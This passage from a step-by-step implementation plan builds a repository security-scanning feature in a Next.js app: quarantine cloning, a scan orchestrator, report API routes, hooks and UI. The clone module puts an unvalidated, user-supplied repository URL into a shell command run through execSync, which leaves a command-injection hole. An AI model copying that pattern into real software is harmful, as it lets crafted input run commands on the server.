    quarantineDir = await cloneToQuarantine("https://github.com/test/repo.git");
    expect(quarantineDir).toBeTruthy();
    expect(existsSync(quarantineDir)).toBe(true);
  });

  it("cleans up the quarantine directory", async () => {
    quarantineDir = await cloneToQuarantine("https://github.com/test/repo.git");
    const dir = quarantineDir;
    await cleanupQuarantine(dir);
    quarantineDir = null;
    expect(existsSync(dir)).toBe(false);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/__tests__/clone.test.ts`

Expected: FAIL.

- [ ] **Step 3: Implement clone module**

Create `src/lib/security/clone.ts`:

```typescript
import { mkdtemp, rm, stat, readdir } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { execSync } from "child_process";

const MAX_CLONE_SIZE_BYTES = 500 * 1024 * 1024; // 500MB

export async function cloneToQuarantine(repoUrl: string): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), "reposcan-"));

  try {
    execSync(
      `git clone --depth 1 --config core.hooksPath=/dev/null "${repoUrl}" "${join(dir, "repo")}"`,
      // Clones into a "repo" subdirectory since mkdtemp creates the parent dir.
      // On Windows, /dev/null as a hooks path simply means "no hooks found" — git
      // does not error, it just skips hooks. This is safe cross-platform.
      { timeout: 120_000, stdio: "pipe" }
    );

    const repoDir = join(dir, "repo");
    const size = await getDirectorySize(repoDir);
    if (size > MAX_CLONE_SIZE_BYTES) {
      await rm(dir, { recursive: true, force: true });
      throw new Error(`Clone exceeds maximum size of 500MB (actual: ${Math.round(size / 1024 / 1024)}MB)`);
    }

    return repoDir;
  } catch (err) {
    await rm(dir, { recursive: true, force: true }).catch(() => {});
    throw err;
  }
}

export async function cleanupQuarantine(dir: string): Promise<void> {
  await rm(dir, { recursive: true, force: true });
}

async function getDirectorySize(dir: string): Promise<number> {
  let totalSize = 0;
  const entries = await readdir(dir, { withFileTypes: true });
  for (const entry of entries) {
    const fullPath = join(dir, entry.name);
    if (entry.isDirectory()) {
      totalSize += await getDirectorySize(fullPath);
    } else {
      const info = await stat(fullPath);
      totalSize += info.size;
    }
  }
  return totalSize;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/__tests__/clone.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/clone.ts src/lib/security/__tests__/clone.test.ts
git commit -m "feat(security): add git clone to quarantine with safety checks"
```

---

### Task 10: Scan Orchestrator

**Files:**
- Create: `src/lib/security/orchestrator.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/__tests__/orchestrator.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, vi, beforeEach } from "vitest";

vi.mock("@/lib/prisma", () => ({
  prisma: {
    securityReport: {
      update: vi.fn().mockResolvedValue({}),
    },
  },
}));

vi.mock("../clone", () => ({
  cloneToQuarantine: vi.fn().mockResolvedValue("/tmp/fake-clone"),
  cleanupQuarantine: vi.fn().mockResolvedValue(undefined),
}));

vi.mock("../scanners", () => ({
  getLocalScanner: vi.fn().mockReturnValue(async () => [
    { testId: "secrets", testName: "Secrets Detection", severity: "high", message: "Found a secret" },
  ]),
  getGitHubScanner: vi.fn().mockReturnValue(async () => []),
}));

import { runScanOrchestrator } from "../orchestrator";
import { prisma } from "@/lib/prisma";

describe("runScanOrchestrator", () => {
  beforeEach(() => { vi.clearAllMocks(); });

  it("updates report status to running then completed", async () => {
    await runScanOrchestrator({
      reportId: "test-report-1",
      repoUrl: "https://github.com/test/repo",
      repoName: "test/repo",
      isExternal: false,
      selectedTests: ["secrets"],
      userId: "user-1",
    });

    const updateCalls = (prisma.securityReport.update as ReturnType<typeof vi.fn>).mock.calls;
    // First call: status -> running
    expect(updateCalls[0][0].data.status).toBe("running");
    // Last call: status -> completed, score defined
    const lastCall = updateCalls[updateCalls.length - 1][0];
    expect(lastCall.data.status).toBe("completed");
    expect(lastCall.data.score).toBeTypeOf("number");
  });

  it("marks report as failed on error", async () => {
    const { cloneToQuarantine } = await import("../clone");
    (cloneToQuarantine as ReturnType<typeof vi.fn>).mockRejectedValueOnce(new Error("Clone failed"));

    await runScanOrchestrator({
      reportId: "test-report-2",
      repoUrl: "https://github.com/test/repo",
      repoName: "test/repo",
      isExternal: false,
      selectedTests: ["secrets"],
      userId: "user-1",
    });

    const updateCalls = (prisma.securityReport.update as ReturnType<typeof vi.fn>).mock.calls;
    const lastCall = updateCalls[updateCalls.length - 1][0];
    expect(lastCall.data.status).toBe("failed");
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/__tests__/orchestrator.test.ts`

Expected: FAIL.

- [ ] **Step 3: Implement orchestrator**

Create `src/lib/security/orchestrator.ts`:

```typescript
import { prisma } from "@/lib/prisma";
import { cloneToQuarantine, cleanupQuarantine } from "./clone";
import { getLocalScanner, getGitHubScanner } from "./scanners";
import { calculateScore, deriveGrade, deriveRecommendation } from "./scoring";
import { SCAN_TESTS, MAX_FINDINGS } from "./types";
import type { Finding, SeverityCounts, ScanTestId } from "./types";

interface OrchestratorInput {
  reportId: string;
  repoUrl: string;
  repoName: string;
  isExternal: boolean;
  selectedTests: string[];
  userId: string;
  octokit?: unknown; // Octokit instance for GitHub scans
}

const TEST_TIMEOUT = 5 * 60 * 1000; // 5 minutes per test

export async function runScanOrchestrator(input: OrchestratorInput): Promise<void> {
  const startTime = Date.now();
  let quarantineDir: string | null = null;

  try {
    // Mark as running
    await prisma.securityReport.update({
      where: { id: input.reportId },
      data: { status: "running" },
    });

    const allFindings: Finding[] = [];
    let completedTests = 0;
    const totalTests = input.selectedTests.length;
    const testResults: Record<string, boolean> = {};

    // Split tests into local and github groups
    const localTests = input.selectedTests.filter((id) => getLocalScanner(id));
    const githubTests = input.selectedTests.filter((id) => getGitHubScanner(id));

    // Clone repo for local scans
    if (localTests.length > 0) {
      quarantineDir = await cloneToQuarantine(input.repoUrl);
    }

    // Parse owner/repo for GitHub scans
    const [owner, repo] = input.repoName.split("/");

    // Run local and GitHub scans in parallel groups
    const runLocalScans = async () => {
      for (const testId of localTests) {
        const scanner = getLocalScanner(testId);
        if (!scanner || !quarantineDir) continue;
        try {
          const findings = await Promise.race([
            scanner(quarantineDir),
            new Promise<Finding[]>((_, reject) =>
              setTimeout(() => reject(new Error(`Scan ${testId} timed out`)), TEST_TIMEOUT)
            ),
          ]);
          allFindings.push(...findings);
          const hasFail = findings.some((f) => f.severity === "critical" || f.severity === "high");
          testResults[testId] = !hasFail;
        } catch {
          testResults[testId] = false;
        }
        completedTests++;
        await updateProgress(input.reportId, completedTests, totalTests);
      }
    };

    const runGitHubScans = async () => {
      for (const testId of githubTests) {
        const scanner = getGitHubScanner(testId);
        if (!scanner) continue;
        if (!input.octokit || input.isExternal) {
          allFindings.push({
            testId, testName: SCAN_TESTS.find((t) => t.id === testId)?.name || testId,
            severity: "info",
            message: input.isExternal
              ? "GitHub API scan skipped for external repository"
              : "GitHub API scan requires authenticated access",
          });
          testResults[testId] = true;
          completedTests++;
          await updateProgress(input.reportId, completedTests, totalTests);
          continue;
        }
        try {
          const findings = await (scanner as Function)(input.octokit, owner, repo);
          allFindings.push(...findings);
          const hasFail = findings.some((f: Finding) => f.severity === "critical" || f.severity === "high");
          testResults[testId] = !hasFail;
        } catch {
          testResults[testId] = false;
        }
        completedTests++;
        await updateProgress(input.reportId, completedTests, totalTests);
      }
    };

    await Promise.all([runLocalScans(), runGitHubScans()]);

    // Calculate results
    const severityCounts = countSeverities(allFindings);
    const score = calculateScore(severityCounts);
    const grade = deriveGrade(score, severityCounts);
    const { recommendation, reason } = deriveRecommendation(grade);
    const testsPassed = Object.values(testResults).filter(Boolean).length;
    const testsFailed = Object.values(testResults).filter((v) => !v).length;

    // Cap findings
    const cappedFindings = capFindings(allFindings);

    // Find top concern
    const topConcern = findTopConcern(cappedFindings);

    // Mark complete
    await prisma.securityReport.update({
      where: { id: input.reportId },
      data: {
        status: "completed",
        score,
        grade,
        recommendation,
        recommendationReason: reason,
        topConcern,
        severityCounts: JSON.stringify(severityCounts),
        testsPassed,
        testsFailed,
        completedTests: totalTests,
        duration: Date.now() - startTime,
        findings: JSON.stringify(cappedFindings),
      },
    });
  } catch (err) {
    await prisma.securityReport.update({
      where: { id: input.reportId },
      data: {
        status: "failed",
        duration: Date.now() - startTime,
        recommendationReason: err instanceof Error ? err.message : "Unknown error",
      },
    });
  } finally {
    if (quarantineDir) {
      await cleanupQuarantine(quarantineDir).catch(() => {});
    }
  }
}

async function updateProgress(reportId: string, completed: number, total: number) {
  await prisma.securityReport.update({
    where: { id: reportId },
    data: { completedTests: completed },
  });
}

function countSeverities(findings: Finding[]): SeverityCounts {
  const counts: SeverityCounts = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
  for (const f of findings) counts[f.severity]++;
  return counts;
}

function capFindings(findings: Finding[]): Finding[] {
  if (findings.length <= MAX_FINDINGS) return findings;
  const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
  const sorted = [...findings].sort((a, b) => severityOrder[a.severity] - severityOrder[b.severity]);
  const capped = sorted.slice(0, MAX_FINDINGS - 1); // -1 to leave room for truncation notice
  capped.push({
    testId: "system",
    testName: "System",
    severity: "info",
    message: `Findings capped at ${MAX_FINDINGS}. ${findings.length - MAX_FINDINGS} additional findings were omitted.`,
  });
  return capped;
}

function findTopConcern(findings: Finding[]): string | null {
  const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
  const sorted = [...findings].sort((a, b) => severityOrder[a.severity] - severityOrder[b.severity]);
  return sorted[0]?.message || null;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/__tests__/orchestrator.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/orchestrator.ts src/lib/security/__tests__/orchestrator.test.ts
git commit -m "feat(security): add scan orchestrator with parallel execution and progress tracking"
```

---

### Task 11: API Routes — List and Create Reports

**Files:**
- Create: `src/app/api/security/reports/route.ts`

- [ ] **Step 1: Write tests**

Create `src/app/api/security/reports/__tests__/route.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, vi, beforeEach } from "vitest";

vi.mock("@/lib/auth", () => ({
  auth: vi.fn().mockResolvedValue({ user: { id: "user-1" }, accessToken: "tok" }),
}));

vi.mock("@/lib/prisma", () => ({
  prisma: {
    securityReport: {
      findMany: vi.fn().mockResolvedValue([]),
      count: vi.fn().mockResolvedValue(0),
      create: vi.fn().mockResolvedValue({ id: "rpt-1" }),
    },
  },
}));

vi.mock("@/lib/security/orchestrator", () => ({
  runScanOrchestrator: vi.fn().mockResolvedValue(undefined),
}));

import { GET, POST } from "../route";
import { NextRequest } from "next/server";

function makeRequest(method: string, body?: Record<string, unknown>, params?: string) {
  const url = `http://localhost/api/security/reports${params ? `?${params}` : ""}`;
  return new NextRequest(url, {
    method,
    ...(body ? { headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) } : {}),
  });
}

describe("GET /api/security/reports", () => {
  beforeEach(() => { vi.clearAllMocks(); });

  it("returns reports list for authenticated user", async () => {
    const res = await GET(makeRequest("GET"));
    expect(res.status).toBe(200);
  });

  it("returns 401 for unauthenticated user", async () => {
    const { auth } = await import("@/lib/auth");
    (auth as ReturnType<typeof vi.fn>).mockResolvedValueOnce(null);
    const res = await GET(makeRequest("GET"));
    expect(res.status).toBe(401);
  });
});

describe("POST /api/security/reports", () => {
  beforeEach(() => { vi.clearAllMocks(); });

  it("creates a report and returns 201", async () => {
    const res = await POST(makeRequest("POST", {
      repoName: "test/repo",
      repoUrl: "https://github.com/test/repo",
      isExternal: false,
      preset: "full",
      selectedTests: ["secrets", "license"],
    }));
    expect(res.status).toBe(201);
    const data = await res.json();
    expect(data.id).toBe("rpt-1");
  });

  it("returns 429 when concurrency limit reached", async () => {
    const { prisma } = await import("@/lib/prisma");
    (prisma.securityReport.count as ReturnType<typeof vi.fn>).mockResolvedValueOnce(2);
    const res = await POST(makeRequest("POST", {
      repoName: "test/repo",
      repoUrl: "https://github.com/test/repo",
      isExternal: false,
      preset: "full",
      selectedTests: ["secrets"],
    }));
    expect(res.status).toBe(429);
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `npx vitest run src/app/api/security/reports/__tests__/route.test.ts`

Expected: FAIL.

- [ ] **Step 3: Implement GET and POST routes**

Create `src/app/api/security/reports/route.ts`:

```typescript
import { NextRequest, NextResponse } from "next/server";
import { auth } from "@/lib/auth";
import { prisma } from "@/lib/prisma";
import { runScanOrchestrator } from "@/lib/security/orchestrator";

const MAX_CONCURRENT_REPORTS = 2;

export async function GET(request: NextRequest) {
  const session = await auth();
  if (!session?.user?.id) {
    return NextResponse.json({ error: "Unauthorized" }, { status: 401 });
  }

  const searchParams = request.nextUrl.searchParams;
  const search = searchParams.get("search") || "";
  const status = searchParams.get("status") || "";
  const age = searchParams.get("age") || "";
  const sort = searchParams.get("sort") || "worst";

  const where: Record<string, unknown> = { userId: session.user.id };
  if (search) where.repoName = { contains: search };
  if (status === "in_progress") {
    where.status = { in: ["pending", "running"] };
  } else if (status === "failed") {
    where.status = "failed";
  } else if (["critical", "warning", "healthy"].includes(status)) {
    where.grade = status;
    where.status = "completed";
  }

  // Age filter: requires fetching user's staleness setting
  if (age === "stale" || age === "fresh") {
    const settings = await prisma.userSettings.findUnique({ where: { userId: session.user.id } });
    const stalenessDays = settings?.securityStalenessDays ?? 30;
    const cutoff = new Date(Date.now() - stalenessDays * 24 * 60 * 60 * 1000);
    if (age === "stale") {
      where.createdAt = { lt: cutoff };
    } else {
      where.createdAt = { gte: cutoff };
    }
  }

  const orderBy: Record<string, string> = {};
  switch (sort) {
    case "worst": orderBy.score = "asc"; break;
    case "best": orderBy.score = "desc"; break;
    case "newest": orderBy.createdAt = "desc"; break;
    case "oldest": orderBy.createdAt = "asc"; break;
    default: orderBy.score = "asc";
  }

  const reports = await prisma.securityReport.findMany({
    where,
    orderBy,
    select: {
      id: true, repoName: true, repoUrl: true, isExternal: true,
      preset: true, status: true, completedTests: true, totalTests: true,
      score: true, grade: true, recommendation: true, topConcern: true,
      severityCounts: true, testsPassed: true, testsFailed: true,
      createdAt: true,
    },
  });

  return NextResponse.json(reports);
}

export async function POST(request: NextRequest) {
  const session = await auth();
  if (!session?.user?.id) {
    return NextResponse.json({ error: "Unauthorized" }, { status: 401 });
  }

  // Check concurrency limit
  const runningCount = await prisma.securityReport.count({
    where: {
      userId: session.user.id,
      status: { in: ["pending", "running"] },
    },
  });
  if (runningCount >= MAX_CONCURRENT_REPORTS) {
    return NextResponse.json(
      { error: "Maximum concurrent reports reached. Wait for current scans to finish." },
      { status: 429 }
    );
  }

  const body = await request.json();
  const { repoName, repoUrl, isExternal, preset, selectedTests } = body;

  if (!repoName || !repoUrl || !selectedTests?.length) {
    return NextResponse.json({ error: "Missing required fields" }, { status: 400 });
  }

  const report = await prisma.securityReport.create({
    data: {
      userId: session.user.id,
      repoName,
      repoUrl,
      isExternal: isExternal || false,
      preset: preset || "custom",
      selectedTests: JSON.stringify(selectedTests),
      totalTests: selectedTests.length,
    },
  });

  // Fire-and-forget: start scan asynchronously
  runScanOrchestrator({
    reportId: report.id,
    repoUrl,
    repoName,
    isExternal: isExternal || false,
    selectedTests,
    userId: session.user.id,
  }).catch(() => {}); // Errors handled inside orchestrator

  return NextResponse.json({ id: report.id }, { status: 201 });
}
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `npx vitest run src/app/api/security/reports/__tests__/route.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/app/api/security/reports/route.ts src/app/api/security/reports/__tests__/route.test.ts
git commit -m "feat(security): add GET/POST API routes for security reports"
```

---

### Task 12: API Routes — Single Report, Status, Delete

**Files:**
- Create: `src/app/api/security/reports/[id]/route.ts`
- Create: `src/app/api/security/reports/[id]/status/route.ts`

- [ ] **Step 1: Write tests for single report routes**

Create `src/app/api/security/reports/[id]/__tests__/route.test.ts` with tests for:
- GET returns report detail for authenticated user
- GET returns 404 for non-existent report
- GET returns 401 for unauthenticated
- DELETE removes report and returns 200
- DELETE returns 404 for non-existent report

- [ ] **Step 2: Write tests for status polling route**

Create `src/app/api/security/reports/[id]/status/__tests__/route.test.ts` with tests for:
- Returns status, completedTests, totalTests for running report
- Returns full data for completed report

- [ ] **Step 3: Run tests to verify they fail**

Run: `npx vitest run src/app/api/security/reports/[id]/`

Expected: FAIL.

- [ ] **Step 4: Implement single report GET/DELETE**

`src/app/api/security/reports/[id]/route.ts`:
- GET: `prisma.securityReport.findFirst({ where: { id, userId } })`, return full report including findings
- DELETE: `prisma.securityReport.delete({ where: { id } })` with ownership check

- [ ] **Step 5: Implement status polling route**

`src/app/api/security/reports/[id]/status/route.ts`:
- GET: Returns `{ status, completedTests, totalTests, score, grade }` — lightweight endpoint for polling

- [ ] **Step 6: Run tests to verify they pass**

Run: `npx vitest run src/app/api/security/reports/[id]/`

Expected: PASS.

- [ ] **Step 7: Commit**

```bash
git add src/app/api/security/reports/[id]/
git commit -m "feat(security): add report detail, status polling, and delete API routes"
```

---

### Task 13: API Routes — Export

**Files:**
- Create: `src/lib/security/export/markdown.ts`
- Create: `src/lib/security/export/pdf.ts`
- Create: `src/lib/security/export/docx.ts`
- Create: `src/app/api/security/reports/[id]/export/route.ts`

- [ ] **Step 1: Install export dependencies**

Run: `npm install @react-pdf/renderer docx`

- [ ] **Step 2: Write test for markdown export**

Create `src/lib/security/export/__tests__/markdown.test.ts`:
- Takes a report object and returns a markdown string
- Includes executive summary section
- Includes findings grouped by test category
- Includes remediation text

- [ ] **Step 3: Run test to verify it fails**

Run: `npx vitest run src/lib/security/export/__tests__/markdown.test.ts`

Expected: FAIL.

- [ ] **Step 4: Implement markdown export**

`src/lib/security/export/markdown.ts` — Takes report data, returns formatted markdown string with executive summary header, severity table, recommendation, and all findings grouped by test category.

- [ ] **Step 5: Run test to verify it passes**

Run: `npx vitest run src/lib/security/export/__tests__/markdown.test.ts`

Expected: PASS.

- [ ] **Step 6: Implement PDF export**

`src/lib/security/export/pdf.ts` — Uses `@react-pdf/renderer` to generate PDF from report data. Creates React PDF document with styled sections for executive summary and findings.

- [ ] **Step 7: Implement DOCX export**

`src/lib/security/export/docx.ts` — Uses `docx` package to generate DOCX. Creates document with heading, table, and paragraph elements mirroring the markdown structure.

- [ ] **Step 8: Implement export API route**

`src/app/api/security/reports/[id]/export/route.ts`:
- GET with `?format=md|pdf|docx` query param
- Fetches report from DB, calls appropriate export function
- Returns file download with correct Content-Type and Content-Disposition headers

- [ ] **Step 9: Commit**

```bash
git add src/lib/security/export/ src/app/api/security/reports/[id]/export/
git commit -m "feat(security): add report export in PDF, DOCX, and Markdown formats"
```

---

## Chunk 4: React Query Hooks and Settings

### Task 14: React Query Hooks

**Files:**
- Create: `src/hooks/use-security-reports.ts`

- [ ] **Step 1: Write test**

Create `src/hooks/__tests__/use-security-reports.test.ts`:

```typescript
import { describe, it, expect, vi } from "vitest";
import { renderHook, waitFor } from "@testing-library/react";
import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { useSecurityReports } from "../use-security-reports";

const createWrapper = () => {
  const queryClient = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  return ({ children }: { children: React.ReactNode }) => (
    <QueryClientProvider client={queryClient}>{children}</QueryClientProvider>
  );
};

describe("useSecurityReports", () => {
  it("fetches reports on mount", async () => {
    global.fetch = vi.fn().mockResolvedValue({
      ok: true,
      json: async () => [{ id: "1", repoName: "test/repo", score: 85, grade: "healthy" }],
    });

    const { result } = renderHook(() => useSecurityReports(), { wrapper: createWrapper() });
    await waitFor(() => expect(result.current.isSuccess).toBe(true));
    expect(result.current.data).toHaveLength(1);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/hooks/__tests__/use-security-reports.test.ts`

Expected: FAIL.

- [ ] **Step 3: Implement hooks**

Create `src/hooks/use-security-reports.ts`:

```typescript
"use client";
import { useQuery, useMutation, useQueryClient } from "@tanstack/react-query";

interface ReportFilters {
  search?: string;
  status?: string;
  age?: string; // "stale" | "fresh" — requires stalenessDays to compute server-side
  sort?: string;
}

export function useSecurityReports(filters?: ReportFilters) {
  const params = new URLSearchParams();
  if (filters?.search) params.set("search", filters.search);
  if (filters?.status) params.set("status", filters.status);
  if (filters?.age) params.set("age", filters.age);
  if (filters?.sort) params.set("sort", filters.sort);
  const qs = params.toString();

  return useQuery({
    queryKey: ["security-reports", filters],
    queryFn: async () => {
      const res = await fetch(`/api/security/reports${qs ? `?${qs}` : ""}`);
      if (!res.ok) throw new Error("Failed to fetch reports");
      return res.json();
    },
    staleTime: 10_000,
  });
}

export function useSecurityReport(id: string) {
  return useQuery({
    queryKey: ["security-report", id],
    queryFn: async () => {
      const res = await fetch(`/api/security/reports/${id}`);
      if (!res.ok) throw new Error("Failed to fetch report");
      return res.json();
    },
    enabled: !!id,
  });
}

export function useReportStatus(id: string, enabled: boolean) {
  return useQuery({
    queryKey: ["security-report-status", id],
    queryFn: async () => {
      const res = await fetch(`/api/security/reports/${id}/status`);
      if (!res.ok) throw new Error("Failed to fetch status");
      return res.json();
    },
    enabled,
    refetchInterval: 3_000, // Poll every 3 seconds
  });
}

export function useCreateReport() {
  const queryClient = useQueryClient();
  return useMutation({
    mutationFn: async (data: {
      repoName: string;
      repoUrl: string;
      isExternal: boolean;
      preset: string;
      selectedTests: string[];
    }) => {
      const res = await fetch("/api/security/reports", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data),
      });
      if (!res.ok) {
        const err = await res.json();
        throw new Error(err.error || "Failed to create report");
      }
      return res.json();
    },
    onSuccess: () => {
      queryClient.invalidateQueries({ queryKey: ["security-reports"] });
    },
  });
}

export function useDeleteReport() {
  const queryClient = useQueryClient();
  return useMutation({
    mutationFn: async (id: string) => {
      const res = await fetch(`/api/security/reports/${id}`, { method: "DELETE" });
      if (!res.ok) throw new Error("Failed to delete report");
      return res.json();
    },
    onSuccess: () => {
      queryClient.invalidateQueries({ queryKey: ["security-reports"] });
    },
  });
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/hooks/__tests__/use-security-reports.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/hooks/use-security-reports.ts src/hooks/__tests__/use-security-reports.test.ts
git commit -m "feat(security): add React Query hooks for security reports"
```

---

### Task 15: Settings — Security Reports Card

**Files:**
- Modify: `src/app/(dashboard)/settings/settings-client.tsx`
- Modify: `src/app/api/settings/sync/route.ts`

- [ ] **Step 1: Add security settings fields to the sync API**

In `src/app/api/settings/sync/route.ts`:

**GET handler:** Add to the response object:
```typescript
securityStalenessDays: settings?.securityStalenessDays ?? 30,
securityDefaultPreset: settings?.securityDefaultPreset ?? "full",
```

**PUT handler:** Add validation for the new fields:
```typescript
if (typeof body.securityStalenessDays === "number") {
  update.securityStalenessDays = body.securityStalenessDays;
}
if (typeof body.securityDefaultPreset === "string") {
  update.securityDefaultPreset = body.securityDefaultPreset;
}
```

- [ ] **Step 2: Add Security Reports settings card to settings page**

In `src/app/(dashboard)/settings/settings-client.tsx`, add a new `SecurityReportsCard` component following the exact pattern of the existing `GitHubSyncCard`:

- State: `securityStalenessDays`, `securityDefaultPreset`, loading/saving/saved states
- Load from `/api/settings/sync` on mount
- Save via PUT to `/api/settings/sync` on change
- Two dropdowns:
  - Staleness threshold: `[7, 14, 30, 60, 90]` days
  - Default preset: `[{ value: "quick", label: "Quick Scan" }, { value: "full", label: "Full Scan" }]` (Custom is intentionally omitted — a default of "custom" has no meaning since there's no saved custom selection)
- Shield icon (`Shield` from lucide-react)
- Title: "Security Reports"
- Description: "Configure security scan defaults"

Add the card to the settings page render, after the existing cards.

- [ ] **Step 3: Verify settings page renders correctly**

Run: `npm run dev` and navigate to `/settings`. Verify:
- New "Security Reports" card appears
- Dropdowns show correct defaults (30 days, Full Scan)
- Changing a value saves and shows "Saved" confirmation

- [ ] **Step 4: Commit**

```bash
git add src/app/(dashboard)/settings/settings-client.tsx src/app/api/settings/sync/route.ts
git commit -m "feat(security): add Security Reports settings card"
```

---

## Chunk 5: UI — Report List Page and New Report Dialog

### Task 16: Report Card Component

**Files:**
- Create: `src/components/security/report-card.tsx`

- [ ] **Step 1: Implement report card**

Create `src/components/security/report-card.tsx`:

The component takes a report summary object and renders the card as shown in the mockup:
- Traffic light circle (red/amber/green/purple for in-progress), with glow effect via `box-shadow`
- Repo name with severity badge label (CRITICAL/WARNING/HEALTHY)
- Age display using relative time ("12 days ago"), stale indicator (warning icon + "Stale") when age exceeds threshold
- Redo button (RefreshCw icon from lucide-react) shown when stale, calls `onRedo` prop
- Severity counts row: colored dots with counts for Critical, High, Medium
- Tests passed/failed: `X/Y` format
- Top concern: lightning bolt prefix, color-tinted
- Score: large number on right, color-matched to traffic light
- In-progress variant: spinner instead of traffic light, progress bar, "X/Y complete" text
- Left border accent in traffic light color
- Clickable (wraps in Next.js `Link` to `/security/reports/${id}`)

Props interface:
```typescript
import type { SeverityCounts } from "@/lib/security/types";

interface ReportSummary {
  id: string;
  repoName: string;
  repoUrl: string;
  isExternal: boolean;
  preset: string;
  selectedTests: string; // JSON string — parsed by parent when needed
  status: string;
  score: number | null;
  grade: string | null;
  severityCounts: SeverityCounts | null; // Parsed from JSON string by the list component before passing down
  testsPassed: number | null;
  testsFailed: number | null;
  totalTests: number;
  completedTests: number;
  topConcern: string | null;
  createdAt: string;
}

interface ReportCardProps {
  report: ReportSummary;
  stalenessDays: number;
  onRedo: (report: ReportSummary) => void; // Full report object so caller can recreate scan
}
```

Note: The API returns `severityCounts` as a JSON string (SQLite stores it as text). The list component parses it via `JSON.parse()` before passing to cards.
```

- [ ] **Step 2: Verify component renders in dev mode**

Start dev server, import the component in a test page, pass mock data for each state (critical, warning, healthy, in-progress). Verify visual output.

- [ ] **Step 3: Commit**

```bash
git add src/components/security/report-card.tsx
git commit -m "feat(security): add report card component with traffic light and stats"
```

---

### Task 17: New Report Dialog

**Files:**
- Create: `src/components/security/new-report-dialog.tsx`

- [ ] **Step 1: Implement new report dialog**

Create `src/components/security/new-report-dialog.tsx`:

Two-step modal using Radix Dialog (`Dialog`, `DialogContent`, `DialogHeader`, `DialogTitle`):

**Step 1 state:**
- Repo search input with autocomplete dropdown
- Fetches vault repos from existing `/api/repos` or similar endpoint for search
- External URL input section below "or" divider
- "Next: Select Tests" button (disabled until repo selected)

**Step 2 state:**
- Preset buttons: Quick Scan, Full Scan, Custom (toggle behavior: clicking a preset checks/unchecks the right tests)
- Checklist grouped by "Local Source Scans" and "GitHub API Scans"
- Each test: checkbox, name, description
- Info note for GitHub API scans
- "Back" and "Run Security Report" buttons
- Submit calls `onSubmit` prop with `{ repoName, repoUrl, isExternal, preset, selectedTests }`

Props:
```typescript
interface NewReportDialogProps {
  open: boolean;
  onClose: () => void;
  onSubmit: (data: {
    repoName: string;
    repoUrl: string;
    isExternal: boolean;
    preset: string;
    selectedTests: string[];
  }) => void;
  defaultPreset: string;
}
```

Uses `SCAN_TESTS` and `SCAN_PRESETS` from `@/lib/security/types` for test definitions and preset mappings.

- [ ] **Step 2: Verify dialog works in dev mode**

Test both steps: search for a repo, select it, advance to step 2, toggle presets, check/uncheck individual tests, submit.

- [ ] **Step 3: Commit**

```bash
git add src/components/security/new-report-dialog.tsx
git commit -m "feat(security): add new report dialog with repo selection and test picker"
```

---

### Task 18: Report List Page

**Files:**
- Modify: `src/app/(dashboard)/security/page.tsx` (replace content)
- Create: `src/app/(dashboard)/security/security-reports-client.tsx`
- Create: `src/components/security/report-list.tsx`
- Delete: `src/app/(dashboard)/security/security-dashboard-client.tsx`

- [ ] **Step 1: Implement report list component**

Create `src/components/security/report-list.tsx`:

Takes reports array, filters state, and callbacks. Renders:
- Search input + filter dropdowns + sort dropdown (status, age, sort)
- Maps reports to `ReportCard` components
- Empty state when no reports: "No security reports yet. Run your first scan."

- [ ] **Step 2: Implement client page component**

Create `src/app/(dashboard)/security/security-reports-client.tsx`:

```typescript
"use client";

import { useState, useEffect, useCallback } from "react";
import { useSecurityReports, useCreateReport } from "@/hooks/use-security-reports";
import { useToast } from "@/components/ui/toast";
import { ReportList } from "@/components/security/report-list";
import { NewReportDialog } from "@/components/security/new-report-dialog";
import { ReportStatusPoller } from "@/components/security/report-status-poller";
import type { SeverityCounts } from "@/lib/security/types";

export function SecurityReportsClient() {
  const [filters, setFilters] = useState({ search: "", status: "", age: "", sort: "worst" });
  const [dialogOpen, setDialogOpen] = useState(false);
  const [stalenessDays, setStalenessDays] = useState(30);
  const [defaultPreset, setDefaultPreset] = useState("full");

  const { data: rawReports, isLoading } = useSecurityReports(filters);
  const createReport = useCreateReport();
  const { showToast } = useToast();

  // Parse severityCounts from JSON strings for each report
  const reports = (rawReports || []).map((r: Record<string, unknown>) => ({
    ...r,
    severityCounts: r.severityCounts ? JSON.parse(r.severityCounts as string) as SeverityCounts : null,
  }));

  // Load settings on mount
  useEffect(() => {
    fetch("/api/settings/sync").then(async (res) => {
      if (res.ok) {
        const data = await res.json();
        setStalenessDays(data.securityStalenessDays ?? 30);
        setDefaultPreset(data.securityDefaultPreset ?? "full");
      }
    }).catch(() => {});
  }, []);

  // Track in-progress report IDs for polling
  const inProgressIds = reports
    .filter((r: { status: string }) => r.status === "pending" || r.status === "running")
    .map((r: { id: string }) => r.id);

  const handleReportComplete = useCallback((id: string, repoName: string, success: boolean) => {
    if (success) {
      showToast({ type: "success", message: `Security report for ${repoName} is complete` });
    } else {
      showToast({ type: "error", message: `Security report for ${repoName} failed` });
    }
  }, [showToast]);

  const handleSubmit = useCallback(async (data: Parameters<typeof createReport.mutate>[0]) => {
